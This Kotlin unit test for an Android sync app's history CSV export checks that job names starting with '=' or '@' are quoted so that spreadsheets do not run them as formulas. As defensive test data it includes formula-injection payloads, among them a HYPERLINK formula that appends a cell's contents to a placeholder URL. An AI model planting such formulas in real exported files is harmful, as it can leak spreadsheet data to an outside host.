package com.allsync.data

import com.allsync.AllSyncApplication
import com.allsync.data.model.Endpoint
import com.allsync.data.model.HistoryEntry
import com.allsync.data.model.Job
import com.allsync.data.model.RunOutcome
import com.allsync.data.model.SyncMethod
import java.time.Duration
import java.time.LocalDateTime
import org.junit.Assert.assertEquals
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.annotation.Config

/** L'export CSV de l'historique, ouvert ensuite dans un tableur. */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [36], application = AllSyncApplication::class)
class HistoryCsvTest {
    private fun row(name: String): List<String> {
        val job = Job(1, name, remote = Endpoint(2, "/"), local = Endpoint(1, "/"), method = SyncMethod.SendMirror)
        val entry = HistoryEntry(
            runId = 1, jobId = 1, at = LocalDateTime.of(2026, 12, 20, 21, 30), duration = Duration.ofSeconds(3),
            outcome = RunOutcome.Success, deleted = 80, renamed = 3,
        )
        return HistoryCsv.build(listOf(entry), mapOf(1L to job)).lines()[1].split(";")
    }

    @Test
    fun `un nom de job ne devient pas une formule`() {
        assertEquals("'=1+1", row("=1+1")[2])
        assertEquals("'@SUM(A1)", row("@SUM(A1)")[2])
        assertEquals("\"'=HYPERLINK(\"\"http://x\"\"&A2)\"", row("=HYPERLINK(\"http://x\"&A2)")[2])
        assertEquals("Photos", row("Photos")[2])
    }

    @Test
    fun `les suppressions puis les renommages sont dans les dernieres colonnes`() =
        assertEquals(listOf("80", "3"), row("Photos").takeLast(2))
}
